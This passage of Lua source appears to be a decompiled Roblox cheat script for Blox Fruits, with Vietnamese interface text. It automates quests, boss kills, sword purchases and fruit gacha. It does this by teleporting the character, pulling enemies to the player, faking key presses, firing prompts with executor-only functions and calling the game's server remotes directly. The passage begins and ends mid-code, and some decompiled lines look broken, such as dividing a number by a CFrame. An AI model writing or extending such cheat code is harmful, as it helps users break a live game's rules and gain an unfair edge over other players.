				local function fn(cframe): boolean
					repeat
						task.wait(0.1)
						_tp(cframe)
					until
						not (_G.CDK and plr.Character and plr.Character:FindFirstChild("HumanoidRootPart"))
						or (cframe.Position - plr.Character.HumanoidRootPart.Position).Magnitude <= 3

					if not _G.CDK then
						return false
					end

					if not plr.Character then
						return false
					end

					if not plr.Character:FindFirstChild("HumanoidRootPart") then
						return false
					end

					if CoreGui:FindFirstChild("     ") then
						CoreGui["     "].Enabled = false
					end

					task.wait(1)
					vim1:SendKeyEvent(true, "E", false, game)
					task.wait(1)
					vim1:SendKeyEvent(false, "E", false, game)
					task.wait(1)
					v32.SkipHiddenDialogue()
					return true
				end

				if tonumber(p.Evil) == 3 or tonumber(p.Good) == 3 then
					local _newCFrame = CFrame.new
					return
				end

				if
					tonumber(p.Good) == 4
					and tonumber(p.Evil) == 4
					and not fn(CFrame.new(
						-12359.1719,
						603.319702,
						-6550.59717,
						0.481593847,
						0,
						-0.87639451,
						0,
						1,
						0,
						0.87639451,
						0,
						0.481593847
					))
				then
					return
				end

				if tonumber(p.Good) ~= 4 then
					return
				end

				if tonumber(p.Evil) ~= 4 then
					return
				end

				if CoreGui:FindFirstChild("     ") then
					CoreGui["     "].Enabled = true
				end

				if GetIn("Cursed Dual Katana") then
					return
				end

				repeat
					task.wait()
					_tp(CFrame.new(-12343.38, 603.38, -6553.7))
					local cdk = _G.CDK
					local v64

					if cdk then
						v64 = (Vector3.new(-12343.3798828125, 603.3800048828125, -6553.7001953125) - plr.Character.HumanoidRootPart.Position).Magnitude <= 3
					else
						v64 = not cdk
					end
				until v64

				if not _G.CDK then
					return
				end

				local v64

				repeat
					task.wait()
					v64 = GetConnectionEnemies("Cursed Skeleton Boss", true)

					if v64 and v64:FindFirstChild("HumanoidRootPart") then
						_tp(v64.HumanoidRootPart.CFrame * CFrame.new(0, 30, 0))
					else
						_tp(CFrame.new(-12343.38, 603.38, -6553.7))
					end
				until not _G.CDK or v64

				if not _G.CDK then
					return
				end

				task.wait(1)
				local v65 = v64 or GetConnectionEnemies("Cursed Skeleton Boss", true)

				if not v65 then
					return
				end

				while true do
					task.wait(0.1)

					if not (plr.Backpack:FindFirstChild("Tushita") or plr.Character:FindFirstChild("Tushita")) then
						commF_:InvokeServer("LoadItem", "Tushita")
					end

					EquipWeapon("Tushita")
					_tp(v65.HumanoidRootPart.CFrame * CFrame.new(0, 30, 0))

					if not _G.CDK then
						return
					end

					if not v65.Parent then
						return
					end

					if v65.Humanoid.Health <= 0 then
						return
					end
				end
			end

			local function v260(p)
				local v64 = v15()

				if not v64 then
					return
				end

				local commF_ = replicated.Remotes.CommF_

				if p.Finished ~= false then
					return
				end

				local evil = tonumber(p.Evil)

				if evil == -3 then
					QuestYama_1 = true
					QuestYama_2 = false
				elseif evil == -4 then
					QuestYama_1 = false
					QuestYama_2 = true
				else
					if evil ~= -5 then
						return
					end

					QuestYama_1 = false
					QuestYama_2 = false
					QuestYama_3 = true
					local hellDimension = workspace.Map:FindFirstChild("HellDimension")

					if not (hellDimension and hellDimension:FindFirstChild("Spawn")) then
						return
					end

					if not ((v64.Position - hellDimension.Spawn.Position).Magnitude <= 1000) then
						return
					end

					local v65 = hellDimension:FindFirstChild("Exit") and #hellDimension.Exit:GetChildren()

					if v65 and v65 == 2 then
						repeat
							task.wait()
							local v66 = v15()

							if v66 and hellDimension:FindFirstChild("Exit") then
								v66.CFrame = hellDimension.Exit.CFrame
							end
						until not _G.CDK_YM or tonumber(commF_:InvokeServer("CDKQuest", "Progress").Evil) == 3
					end

					EquipWeapon(_G.SelectWeapon)

					if tonumber(commF_:InvokeServer("CDKQuest", "Progress").Evil) == 3 then
						return
					else
						local v66 = { "T1Yama", "T2Yama", "T3Yama" }

						for i, childName in ipairs({ "Torch1", "Torch2", "Torch3" }) do
							if _G[v66[i]] then
								continue
							end

							local folder = hellDimension:FindFirstChild(childName)

							if folder and folder:FindFirstChild("Particles") then
								repeat
									task.wait()
									local v67 = v15()

									if v67 then
										_tp(folder.Particles.CFrame)
									end

									local v68

									if v67 then
										v68 = (folder.Particles.Position - v67.Position).Magnitude <= 10
									else
										v68 = not v67
									end
								until v68 or not _G.CDK_YM

								if not _G.CDK_YM then
									return
								end

								local v67 = v15()
								local v68

								for _, proximityPrompt in pairs(folder:GetDescendants()) do
									if proximityPrompt:IsA("ProximityPrompt") then
										v68 = proximityPrompt
										break
									end
								end

								local proximityPrompt

								if v68 or not v67 then
									proximityPrompt = v68
								else
									local v69, v70, v71 = pairs(hellDimension:GetDescendants())
									local v72

									if type(v69) == "function" then
										v72 = v69
										v69 = v70
									else
										local metatable = getmetatable(v69)
										local v73 = type(metatable) == "table" and rawget(metatable, "__iter")

										if v73 then
											v72, v69, v71 = v73(v69)
										else
											v72 = next
											v71 = nil
										end
									end

									repeat
										v71, proximityPrompt = v72(v69, v71)

										if v71 == nil then
											proximityPrompt = v68
											break
										end
									until
										proximityPrompt:IsA("ProximityPrompt")
										and proximityPrompt.Parent
										and proximityPrompt.Parent:IsA("BasePart")
										and (proximityPrompt.Parent.Position - v67.Position).Magnitude <= 15
								end

								if proximityPrompt then
									local v69 = tick() + 0.5

									repeat
										task.wait(Sec)
										local v70 = v15()

										if v70 then
											v70.CFrame = folder.Particles.CFrame
										end

										fireproximityprompt(proximityPrompt)
									until v69 < tick() or not proximityPrompt.Parent
								end

								local v69 = tick() + 2
								local v70 = _G.CDK_YM

								while v70 do
									local v71 = false

									for _, child in pairs(workspace.Enemies:GetChildren()) do
										if not (child:FindFirstChild("HumanoidRootPart") and (child.HumanoidRootPart.Position - hellDimension.Spawn.Position).Magnitude <= 300 and child:FindFirstChild("Humanoid")) then
											continue
										end

										if not (child.Humanoid.Health > 0) then
											continue
										end

										repeat
											task.wait()
											v6.Kill(child, _G.CDK_YM)
											BringEnemy()
											local CDK_YM = _G.CDK_YM
											local v72

											if CDK_YM then
												v72 = child.Humanoid.Health <= 0
											else
												v72 = not CDK_YM
											end
										until
											v72
											or not child.Parent
											or tonumber(commF_:InvokeServer("CDKQuest", "Progress").Evil) == 3

										v71 = true
									end

									v70 = v71 or tick() < v69 or v71
									task.wait(0.1)

									if v70 then
										v70 = _G.CDK_YM
									end
								end

								_G[v66[i]] = true
								task.wait(0.1)
							end

							if tonumber(commF_:InvokeServer("CDKQuest", "Progress").Evil) == 3 then
								return
							end
						end
					end
				end
			end

			local function v261()
				if not v15() then
					return
				end

				local commF_ = replicated.Remotes.CommF_

				if tonumber(commF_:InvokeServer("CDKQuest", "Progress").Evil) ~= -5 then
					return
				end

				local _map = workspace.Map
			end

			local function v262(p)
				if not v15() then
					return
				end

				local _commF_ = replicated.Remotes.CommF_

				if p.Finished ~= false then
					return
				end

				local good = tonumber(p.Good)

				if good == -3 then
					QuestTushita_1 = true
					QuestTushita_2 = false
				elseif good ~= -4 then
					if good ~= -5 then
						return
					end

					QuestTushita_1 = false
					QuestTushita_2 = false
				end
			end

			task.spawn(function()
				while task.wait(Sec) do
					if not _G.AutoCDKFully then
						continue
					end

					if pcall(function()
						if not v15() then
							return
						end

						if not v6.Alive(plr.Character) then
							return
						end

						if GetIn("Cursed Dual Katana") then
							v257(nil)
							_G.AutoCDKFully = false
							v256:SetDesc("Đã có Cursed Dual Katana.")
							v258:Set(false)
						elseif GetIn("Yama") and GetIn("Tushita") then
							local v64 = 0
							local v65 = 0

							for _, v66 in pairs(GetInventoryByType("Sword")) do
								if v66.Name == "Yama" then
									v64 = tonumber(v66.Mastery) or 0
								elseif v66.Name == "Tushita" then
									v65 = tonumber(v66.Mastery) or 0
								end
							end

							if v64 < 350 or v65 < 350 then
								v257(nil)
								v256:SetDesc("Cần Yama và Tushita đạt 350 mastery.")
							else
								local commF_ = replicated.Remotes.CommF_

								if not (GetBP("Yama") or GetBP("Tushita")) then
									commF_:InvokeServer("LoadItem", "Tushita")
								elseif tostring(commF_:InvokeServer("CDKQuest", "OpenDoor")) == "opened" then
									local v66 = commF_:InvokeServer("CDKQuest", "Progress")

									if not _G.AutoCDKFully then
										return
									end

									if type(v66) ~= "table" then
										return
									end

									local good = tonumber(v66.Good)
									local evil = tonumber(v66.Evil)

									if good == 3 or evil == 3 or good == 4 and evil == 4 then
										v257("Final")
										v256:SetDesc("CDK: Bệ kiếm / nhiệm vụ cuối")
										v259(v66)
									else
										local v67 = good == 4 and "Evil" or good == -2 and "Evil" or "Good"
										local v68 = v67 == "Good" and good or evil

										if v66.Finished == false and not (v68 and v68 >= 0 and v68 < 3) then
											v257(v67)
											v256:SetDesc(v67 == "Good" and "CDK: Nhiệm vụ Tushita" or "CDK: Nhiệm vụ Yama")

											if v67 == "Good" then
												v262(v66)
											else
												v260(v66)

												if not _G.CDK_YM then
													return
												end

												v261()
											end
										else
											v257(nil)
											v256:SetDesc(v67 == "Good" and "Đang nhận nhiệm vụ Tushita..." or "Đang nhận nhiệm vụ Yama...")
											commF_:InvokeServer("CDKQuest", "StartTrial", v67)
										end
									end
								else
									v257(nil)
									v256:SetDesc("Đang mở cửa CDK...")
									commF_:InvokeServer("CDKQuest", "OpenDoor", true)
								end
							end
						else
							v257(nil)
							v256:SetDesc("Cần có Yama và Tushita.")
						end
					end) then
						continue
					end

					if not _G.AutoCDKFully then
						continue
					end

					v256:SetDesc("Chưa xử lý được nhiệm vụ CDK.")
				end
			end)
			v56 = 657956238
		end

		if World2 then
			callback3:AddSection("True Triple Katana Sword")
			local v263 = callback3:AddParagraph("Legendary Sword", "Trạng Thái: Đang kiểm tra...")
			task.spawn(function()
				while task.wait(5) do
					pcall(function()
						local v61 = replicated.Remotes.CommF_:InvokeServer("LegendarySwordDealer", "1")

						if v61 == "Shizu" or v61 == "Oroshi" or v61 == "Saishi" then
							v263:SetDesc("Đang bán: " .. v61)
						elseif type(v61) ~= "string" then
							v263:SetDesc("Chưa tìm thấy Dealer")
						elseif v61 == "" then
							v263:SetDesc("Chưa tìm thấy Dealer")
						else
							v263:SetDesc(v61)
						end
					end)
				end
			end)
			callback3:AddToggle({
				Name = "Auto Buy Legendary Sword",
				Default = false,
				Description = "Tự động mua kiếm huyền thoại",
				Flag = "AutoBuyLegendary",
				Callback = function(p)
					AutoBuyLegendary = p
				end,
			})
			task.spawn(function()
				while task.wait(2) do
					pcall(function()
						if not AutoBuyLegendary then
							return
						end

						replicated.Remotes.CommF_:InvokeServer("LegendarySwordDealer", "2")
					end)
				end
			end)
			callback3:AddButton({
				Name = "Buy Legendary Sword",
				Description = "Mua kiếm huyền thoại",
				Callback = function()
					replicated.Remotes.CommF_:InvokeServer("LegendarySwordDealer", "2")
				end,
			})
			callback3:AddButton({
				Name = "Buy True Triple Katana Sword",
				Description = "Mua tam bảo kiếm",
				Callback = function()
					replicated.Remotes.CommF_:InvokeServer("MysteriousMan", "2")
				end,
			})
			callback3:AddToggle({
				FarmFlags = { "Tp_LgS" },
				Name = "Tween to Legendary Sword Dealer",
				Description = "Di chuyển đến người bán kiếm",
				Default = false,
				Flag = "TweenToLegendarySwordDealer",
				Callback = function(tp_LgS)
					_G.Tp_LgS = tp_LgS
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if _G.Tp_LgS then
						pcall(function()
							for _, child in pairs(replicated.NPCs:GetChildren()) do
								if string.find(child.Name, "Legendary Sword Dealer") then
									_tp(child.HumanoidRootPart.CFrame)
								end
							end
						end)
					end
				end
			end)
		end

		if World1 then
			callback3:AddToggle({
				FarmFlags = { "AutoSaw" },
				Name = "Auto Saw Sword",
				Description = "Tự động farm Saw Sword",
				Default = false,
				Flag = "AutoSawSword",
				Callback = function(autoSaw)
					_G.AutoSaw = autoSaw
				end,
			})
			task.spawn(function()
				while task.wait(0.2) do
					pcall(function()
						if not _G.AutoSaw then
							return
						end

						local v60 = GetConnectionEnemies("The Saw")

						if v60 then
							repeat
								task.wait()
								v6.Kill(v60, _G.AutoSaw)
								BringEnemy()
								local autoSaw = _G.AutoSaw
								local v61 = if autoSaw then v60.Humanoid.Health <= 0 else not autoSaw
							until v61
						else
							_tp(CFrame.new(-784.89715576172, 72.427383422852, 1603.5822753906))
						end
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "AutoSaber" },
				Name = "Auto Saber Sword",
				Description = "Tự động farm Saber Sword",
				Default = false,
				Flag = "AutoSaberSword",
				Callback = function(autoSaber)
					_G.AutoSaber = autoSaber
				end,
			})
			task.spawn(function()
				while task.wait(0.2) do
					pcall(function()
						local v60 = _G.AutoSaber and plr.Data.Level.Value >= 200

						if v60 then
							local saber = plr.Backpack:FindFirstChild("Saber")

							if saber then
								v60 = not saber
							else
								v60 = not plr.Character:FindFirstChild("Saber")
							end
						end

						if not v60 then
							return
						end

						local v61 = replicated.Remotes.CommF_:InvokeServer("ProQuestProgress")

						if v61.UsedTorch == false then
							for _, child in pairs(workspace.Map.Jungle.QuestPlates:GetChildren()) do
								if table.find({ "Plate1", "Plate2", "Plate3", "Plate4", "Plate5" }, child.Name) then
									child.Button.CFrame = plr.Character.HumanoidRootPart.CFrame
								end
							end

							replicated.Remotes.CommF_:InvokeServer("ProQuestProgress", "GetTorch")
							EquipWeapon("Torch")
							replicated.Remotes.CommF_:InvokeServer("ProQuestProgress", "DestroyTorch")
						else
							local v62 = 2078985898

							if v61.UsedCup == false then
								replicated.Remotes.CommF_:InvokeServer("ProQuestProgress", "GetCup")
								EquipWeapon("Cup")
								replicated.Remotes.CommF_:InvokeServer("ProQuestProgress", "FillCup", plr.Character.Cup)
								replicated.Remotes.CommF_:InvokeServer("ProQuestProgress", "SickMan")
							elseif v61.KilledMob == false then
								replicated.Remotes.CommF_:InvokeServer("ProQuestProgress", "RichSon")
								local mobLeader = workspace.Enemies:FindFirstChild("Mob Leader")

								if not mobLeader then
									_tp(CFrame.new(-2848.59399, 7.4272871, 5342.44043), 1.5)
								elseif v6.Alive(mobLeader) then
									while true do
										task.wait()
										v6.Kill(mobLeader, _G.AutoSaber)
										BringEnemy()

										if not _G.AutoSaber then
											break
										end

										if not mobLeader.Parent then
											return
										end

										if mobLeader.Humanoid.Health <= 0 then
											return
										end
									end
								else
									_tp(CFrame.new(-2848.59399, 7.4272871, 5342.44043), 1.5)
								end
							elseif v61.UsedRelic == false then
								replicated.Remotes.CommF_:InvokeServer("ProQuestProgress", "RichSon")
								EquipWeapon("Relic")
								local cframe = CFrame.new(-1460.86, 46.31, 47.85)

								if (plr.Character.HumanoidRootPart.Position - cframe.Position).Magnitude > 10 then
									cframe = v62 / cframe
								else
									_tp(workspace.Map.Jungle.Final.Handle.CFrame, 1.5)
								end
							elseif
								workspace.Enemies:FindFirstChild("Saber Expert")
								or replicated:FindFirstChild("Saber Expert")
							then
								for _, child in pairs(workspace.Enemies:GetChildren()) do
									if not (child.Name == "Saber Expert" and v6.Alive(child)) then
										continue
									end

									repeat
										task.wait()
										v6.Kill(child, _G.AutoSaber)
										BringEnemy()
									until child.Humanoid.Health <= 0 or not _G.AutoSaber

									if child.Humanoid.Health <= 0 then
										replicated.Remotes.CommF_:InvokeServer("ProQuestProgress", "PlaceRelic")
									end
								end
							else
								_tp(CFrame.new(
									-1401.85046,
									29.9773273,
									8.81916237,
									0.85820812,
									8.76083845e-8,
									0.513301849,
									-8.55007443e-8,
									1,
									-2.77243419e-8,
									-0.513301849,
									-2.00944328e-8,
									0.85820812
								))
							end
						end
					end)
				end
			end)
		end

		if World2 then
			callback3:AddToggle({
				FarmFlags = { "IceBossRen" },
				Name = "Auto Rengoku Sword",
				Description = "Tự động farm Rengoku Sword",
				Default = false,
				Flag = "AutoRengokuSword",
				Callback = function(iceBossRen)
					_G.IceBossRen = iceBossRen
				end,
			})
			task.spawn(function()
				while task.wait(0.1) do
					pcall(function()
						if not _G.IceBossRen then
							return
						end

						local v60 = GetConnectionEnemies("Awakened Ice Admiral")

						if v60 then
							while true do
								task.wait()
								v6.Kill(v60, _G.IceBossRen)
								BringEnemy()

								if not _G.IceBossRen then
									break
								end

								if not v60.Parent then
									return
								end

								if v60.Humanoid.Health <= 0 then
									return
								end
							end
						else
							_tp(CFrame.new(5668.9780273438, 28.519989013672, -6483.3520507813))
						end
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "KeysRen" },
				Name = "Auto Key Rengoku",
				Description = "Tự động lấy key Rengoku",
				Default = false,
				Flag = "AutoKeyRengoku",
				Callback = function(keysRen)
					_G.KeysRen = keysRen
				end,
			})
			task.spawn(function()
				while task.wait(0.1) do
					pcall(function()
						if not _G.KeysRen then
							return
						end

						if plr.Backpack:FindFirstChild(v116[3]) or plr.Character:FindFirstChild(v116[3]) then
							EquipWeapon(v116[3])
							task.wait(0.1)
							_tp(CFrame.new(6571.1201171875, 299.23028564453, -3567535 / 512))
						else
							local v60 = GetConnectionEnemies(v116)

							if v60 then
								while true do
									task.wait()
									v6.Kill(v60, _G.KeysRen)
									BringEnemy()

									if plr.Backpack:FindFirstChild(v116[3]) then
										break
									end

									if not _G.KeysRen then
										return
									end

									if not v60.Parent then
										return
									end

									if v60.Humanoid.Health <= 0 then
										return
									end
								end
							else
								_tp(CFrame.new(2785135 / 512, 84.420944213867, -6715.1635742188))
							end
						end
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "DarkBladev3" },
				Name = "Auto Dark Blade V3",
				Description = "Tự động farm Dark Blade V3",
				Default = false,
				Flag = "AutoDarkBladeV3",
				Callback = function(darkBladev)
					_G.DarkBladev3 = darkBladev
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if not _G.DarkBladev3 then
							return
						end

						if not World2 then
							return
						end

						if not GetBP("Dark Blade") then
							replicated.Remotes.CommF_:InvokeServer("LoadItem", "Dark Blade")
						end

						if not (GetBP("Fist of Darkness") > 1) then
							_G.AutoFarmChest = true
							return
						end

						if not workspace.Enemies:FindFirstChild("Darkbeard") then
							_tp(CFrame.new(941333 / 256, 62.751937866211, -3144.8332519531))
							return
						end

						if not GetConnectionEnemies("Darkbeard") then
							return
						end

						if GetBP("Fist of Darkness") >= 1 then
							repeat
								task.wait()
								_tp(CFrame.new(-5719.36376953125, 48.50590515136719, -782.9759521484375))
								local darkBladev3 = _G.DarkBladev3
								local v60

								if darkBladev3 then
									v60 = (plr.Character.HumanoidRootPart.Position - CFrame.new(
										-5719.36376953125,
										48.50590515136719,
										-782.9759521484375
									).Position).Magnitude <= 5
								else
									v60 = not darkBladev3
								end
							until v60

							fireclickdetector(workspace.Map.GraveIsland.Mountain.Rocks.Button.ClickDetector)
						end
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "AutoEcBoss" },
				Name = "Auto Midnight Blade",
				Description = "Tự động farm Midnight Blade",
				Default = false,
				Flag = "AutoMidnightBlade",
				Callback = function(autoEcBoss)
					_G.AutoEcBoss = autoEcBoss
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if not _G.AutoEcBoss then
							return
						end

						if GetM("Ectoplasm") >= 99 then
							replicated.Remotes.CommF_:InvokeServer("Ectoplasm", "Buy", 3)
							return
						end

						if not (GetM("Ectoplasm") <= 99) then
							return
						end

						local v60 = GetConnectionEnemies("Cursed Captain")

						if v60 then
							while true do
								task.wait()
								v6.Kill(v60, _G.AutoEcBoss)
								BringEnemy()

								if not _G.AutoEcBoss then
									break
								end

								if not v60.Parent then
									return
								end

								if v60.Humanoid.Health <= 0 then
									return
								end
							end
						else
							_tp(CFrame.new(916.928589, 181.092773, 33422))
						end
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "Auto_Def_DarkCoat" },
				Name = "Auto Darkbeard",
				Description = "Tự động farm Darkbeard",
				Default = false,
				Flag = "AutoDarkbeard",
				Callback = function(auto_Def_DarkCoat)
					_G.Auto_Def_DarkCoat = auto_Def_DarkCoat
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if _G.Auto_Def_DarkCoat then
						pcall(function()
							if GetBP("Fist of Darkness") and not workspace.Enemies:FindFirstChild("Darkbeard") then
								EquipWeapon("Fist of Darkness")
								_tp(workspace.Map.DarkbeardArena.Summoner.Detection.CFrame)
							elseif GetConnectionEnemies("Darkbeard") then
								local v60 = GetConnectionEnemies("Darkbeard")

								if v60 then
									while true do
										task.wait()
										v6.Kill(v60, _G.Auto_Def_DarkCoat)
										BringEnemy()

										if not _G.Auto_Def_DarkCoat then
											break
										end

										if not v60.Parent then
											return
										end

										if v60.Humanoid.Health <= 0 then
											return
										end
									end
								end
							else
								if GetBP("Fist of Darkness") then
									return
								end

								if not GetConnectionEnemies("Darkbeard") then
									while true do
										task.wait(0.1)
										_G.AutoFarmChest = true

										if not _G.Auto_Def_DarkCoat then
											break
										end

										if GetBP("Fist of Darkness") then
											_G.AutoFarmChest = false
											return
										end

										if GetConnectionEnemies("Darkbeard") then
											_G.AutoFarmChest = false
											return
										end
									end

									_G.AutoFarmChest = false
								end
							end
						end)
					end
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "Auto_DonAcces" },
				Name = "Auto Unlocked Don Swan",
				Description = "Tự động mở khóa Don Swan",
				Default = false,
				Flag = "AutoUnlockedDonSwan",
				Callback = function(auto_DonAcces)
					_G.Auto_DonAcces = auto_DonAcces
				end,
			})
			task.spawn(function()
				while task.wait(0.1) do
					if _G.Auto_DonAcces then
						pcall(function()
							if replicated.Remotes.CommF_:InvokeServer("GetUnlockables").FlamingoAccess ~= nil then
								return
							end

							if not (plr.Data.Level.Value >= 1500) then
								return
							end

							local names = {}
							local v60 = {}

							for _, v61 in next, replicated:WaitForChild("Remotes").CommF_:InvokeServer("GetFruits") do
								if v61.Price >= 1000000 then
									table.insert(names, v61.Name)
								end
							end

							for _, v61 in pairs(replicated.Remotes.CommF_:InvokeServer("getInventoryFruits")) do
								for k, v62 in pairs(v61) do
									if k == "Name" then
										table.insert(v60, v62)
									end
								end
							end

							replicated.Modules.Net["RF/GachaNetworkRF"]:InvokeServer({
								Context = "Purchase",
								BoxName = "ZiolesGacha",
							})

							for _, v61 in pairs(names) do
								for _, childName in pairs(v60) do
									if not (v61 == childName and replicated.Remotes.CommF_:InvokeServer("GetUnlockables").FlamingoAccess == nil) then
										continue
									end

									_G.StoreF = false

									if plr.Backpack:FindFirstChild(childName) then
										replicated.Remotes.CommF_:InvokeServer("TalkTrevor", "1")
										replicated.Remotes.CommF_:InvokeServer("TalkTrevor", "2")
										replicated.Remotes.CommF_:InvokeServer("TalkTrevor", "3")
									else
										replicated.Remotes.CommF_:InvokeServer("LoadFruit", tostring(v61))
									end
								end
							end

							if replicated.Remotes.CommF_:InvokeServer("GetUnlockables").FlamingoAccess ~= nil then
								_G.StoreF = true
								_G.Auto_DonAcces = false
							end
						end)
					end
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "Auto_SwanGG" },
				Name = "Auto Swan Glasses",
				Description = "Tự động làm nhiệm vụ kính thiên nga",
				Default = false,
				Flag = "AutoSwanGlasses",
				Callback = function(auto_SwanGG)
					_G.Auto_SwanGG = auto_SwanGG
				end,
			})
			task.spawn(function()
				while task.wait(0.2) do
					if _G.Auto_SwanGG then
						pcall(function()
							local v60 = GetConnectionEnemies("Don Swan")

							if v60 then
								while true do
									task.wait()
									v6.Kill(v60, _G.Auto_SwanGG)
									BringEnemy()

									if not _G.Auto_SwanGG then
										break
									end

									if not v60.Parent then
										return
									end

									if v60.Humanoid.Health <= 0 then
										return
									end
								end
							else
								_tp(CFrame.new(2286.2004394531, 15.177839279175, 863.8388671875))
							end
						end)
					end
				end
			end)
		end

		if World3 then
			callback3:AddToggle({
				FarmFlags = { "AutoBigmom" },
				Name = "Auto Bigmom",
				Description = "Tự động farm Bigmom",
				Default = false,
				Flag = "AutoBigmom",
				Callback = function(autoBigmom)
					_G.AutoBigmom = autoBigmom
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if _G.AutoBigmom then
						pcall(function()
							local v60 = GetConnectionEnemies("Cake Queen")

							if v60 then
								while true do
									task.wait()
									v6.Kill(v60, _G.AutoBigmom)
									BringEnemy()

									if not _G.AutoBigmom then
										break
									end

									if not v60.Parent then
										return
									end

									if v60.Humanoid.Health <= 0 then
										return
									end
								end
							else
								_tp(CFrame.new(-709.3132934570312, 381.6005859375, -5637835 / 512))
							end
						end)
					end
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "Auto_Cavender" },
				Name = "Auto Canvendish Sword",
				Description = "Tự động farm Canvendish Sword",
				Default = false,
				Flag = "AutoCanvendishSword",
				Callback = function(auto_Cavender)
					_G.Auto_Cavender = auto_Cavender
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if not _G.Auto_Cavender then
							return
						end

						local v60 = GetConnectionEnemies("Beautiful Pirate")

						if v60 then
							repeat
								task.wait()
								v6.Kill(v60, _G.Auto_Cavender)
								BringEnemy()
								local auto_Cavender = _G.Auto_Cavender
								local v61 = if auto_Cavender then v60.Humanoid.Health <= 0 else not auto_Cavender
							until v61
						else
							_tp(CFrame.new(5283.609375, 22.56223487854, -110.78285217285))
						end
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "TwinHook" },
				Name = "Auto Twin Hooks",
				Description = "Tự động farm Twin Hooks",
				Default = false,
				Flag = "AutoTwinHooks",
				Callback = function(twinHook)
					_G.TwinHook = twinHook
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if not _G.TwinHook then
							return
						end

						local v60 = GetConnectionEnemies("Captain Elephant")

						if v60 then
							while true do
								task.wait()
								v6.Kill(v60, _G.TwinHook)
								BringEnemy()

								if not _G.TwinHook then
									break
								end

								if not v60.Parent then
									return
								end

								if v60.Humanoid.Health <= 0 then
									return
								end
							end
						else
							_tp(CFrame.new(-13376.7578125, 433.28689575195, -4132553 / 512))
						end
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "AutoSerpentBow" },
				Name = "Auto Serpent Bow",
				Description = "Tự động farm Serpent Bow",
				Default = false,
				Flag = "AutoSerpentBow",
				Callback = function(autoSerpentBow)
					_G.AutoSerpentBow = autoSerpentBow
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if _G.AutoSerpentBow then
						pcall(function()
							local v60 = GetConnectionEnemies("Hydra Leader")

							if v60 then
								while true do
									task.wait()
									v6.Kill(v60, _G.AutoSerpentBow)
									BringEnemy()

									if not _G.AutoSerpentBow then
										break
									end

									if not v60.Parent then
										return
									end

									if v60.Humanoid.Health <= 0 then
										return
									end
								end
							else
								_tp(CFrame.new(5821.89794921875, 1019.0950927734375, -73.71923065185547))
							end
						end)
					end
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "AutoKilo" },
				Name = "Auto Lei Accessory",
				Description = "Tự động farm Lei Accessory",
				Default = false,
				Flag = "AutoLeiAccessory",
				Callback = function(autoKilo)
					_G.AutoKilo = autoKilo
				end,
			})
			task.spawn(function()
				while task.wait(0.2) do
					if _G.AutoKilo then
						pcall(function()
							local v60 = GetConnectionEnemies("Kilo Admiral")

							if v60 then
								while true do
									task.wait()
									v6.Kill(v60, _G.AutoKilo)
									BringEnemy()

									if not _G.AutoKilo then
										break
									end

									if not v60.Parent then
										return
									end

									if v60.Humanoid.Health <= 0 then
										return
									end
								end
							else
								_tp(CFrame.new(2764.2233886719, 432.46154785156, -7144.4580078125))
							end
						end)
					end
				end
			end)
		end

		Players = v32:MakeTab({ Title = "Fruits / Raid", Icon = "cherry" })
		Players:AddSection("Fruits / Raiding")
		local v264 = Players:AddParagraph("Check Fruit", "Đang kiểm tra...")
		task.spawn(function()
			while task.wait(1) do
				pcall(function()
					for _, child in ipairs(game.Workspace:GetChildren()) do
						if
							(child:IsA("Tool") or child:IsA("Model"))
							and (child.Name:sub(-6) == " Fruit" or child.Name == "Fruit ")
							and #child:GetChildren() > 0
						then
							v264:SetDesc(" Find " .. child.Name)
							return
						end
					end

					v264:SetDesc("Không Có Trái")
				end)
			end
		end)
		Players:AddSection("Stock Fruits")

		local function v265(price)
			return tostring(price):reverse():gsub("%d%d%d", "%1,"):reverse():gsub("^,", "")
		end

		local v266 = Players:AddParagraph({
			Name = "Normal Stock",
			Text = "Đang tải dữ liệu từ Server...",
		})
		local v267 = Players:AddParagraph({
			Name = "Mirage Stock",
			Text = "Đang tải dữ liệu từ Server...",
		})

		local function v268(object, p)
			local v63 = { "GetFruits", p }
			local success, result = pcall(function()
				local ReplicatedStorage = game:GetService("ReplicatedStorage")
				return ReplicatedStorage:WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer(unpack(v63))
			end)
			local v64

			if success and type(result) == "table" then
				v64 = ""

				for _, v65 in pairs(result) do
					if v65.OnSale == true then
						v64 ..= v65.Name .. " | Giá: " .. v265(v65.Price) .. "$\n"
					end
				end
			else
				v64 = ""
			end

			if v64 == "" then
				object:SetDesc("Đang cập nhật / Không có trái nào bán")
			else
				object:SetDesc(v64)
			end
		end

		v268(v266, false)
		v268(v267, true)
		task.spawn(function()
			while task.wait(30) do
				v268(v266, false)
				v268(v267, true)
			end
		end)
		local v269 = replicated:WaitForChild("Controllers"):WaitForChild("UI"):WaitForChild("FruitShop")
		local v270
		v2, v270 = pcall(function()
			return require(v269)
		end)

		if v2 then
			Players:AddButton({
				Name = "Open Fruit Shop",
				Description = "Mở cửa hàng bán Trái Ác Quỷ",
				Callback = function()
					pcall(function()
						replicated:WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer("GetFruits", false)

						if not v270.Open then
							return
						end

						v270:Open()
					end)
				end,
			})
		end

		Players:AddButton({
			Name = "Random Fruits",
			Description = "Mua ngẫu nhiên trái ác quỷ",
			Callback = function()
				replicated.Modules.Net["RF/GachaNetworkRF"]:InvokeServer({
					Context = "Purchase",
					BoxName = "ZiolesGacha",
				})
			end,
		})
		Players:AddToggle({
